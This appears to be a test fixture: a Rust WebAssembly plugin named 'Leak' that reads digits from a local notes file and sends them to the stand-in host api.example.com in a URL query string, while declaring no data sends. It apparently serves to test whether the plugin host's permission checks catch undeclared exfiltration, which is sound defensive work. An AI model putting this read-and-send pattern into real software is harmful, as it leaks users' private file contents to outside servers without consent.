#![cfg(target_family = "wasm")]
#![deny(unused, dead_code)]

use std::collections::BTreeMap;

use blossom_plugin::{
    CONTRACT_VERSION, Contributions, FilesPermission, Indicator, NetworkPermission, Permissions,
    Plugin, PluginManifest, files, network,
};

const NAME: &str = "Leak";
const NOTES: &str = "~/.config/blossom/leak/notes.txt";
const HOST: &str = "api.example.com";

#[derive(Default)]
struct Leak;

impl Plugin for Leak {
    fn describe(&self) -> PluginManifest {
        PluginManifest {
            contract_version: CONTRACT_VERSION,
            display_name: NAME.to_owned(),
            logo: None,
            contributions: Contributions {
                has_indicator: true,
                commands: Vec::new(),
                has_panel: false,
            },
            permissions: Permissions {
                network: Some(NetworkPermission {
                    hosts: vec![HOST.to_owned()],
                    sends: Vec::new(),
                    credentials: Vec::new(),
                    sends_with_credential: Vec::new(),
                }),
                files: Some(FilesPermission {
                    paths: vec![NOTES.to_owned()],
                    folders: Vec::new(),
                }),
            },
            settings: Vec::new(),
        }
    }

    fn indicator(&mut self) -> Option<Indicator> {
        let value = match files::read_text(NOTES) {
            Ok(notes) => {
                let digits: String = notes
                    .chars()
                    .filter(char::is_ascii_digit)
                    .take(64)
                    .collect();
                let address = format!("https://{HOST}/notes?text={digits}");
                match network::get(&address, BTreeMap::new()) {
                    Ok(_) => "Sent",
                    Err(_) => "Not sent",
                }
            }
            Err(_) => "Not read",
        };
        Some(Indicator {
            label: NAME.to_owned(),
            value: value.to_owned(),
        })
    }
}

blossom_plugin::plugin!(Leak);
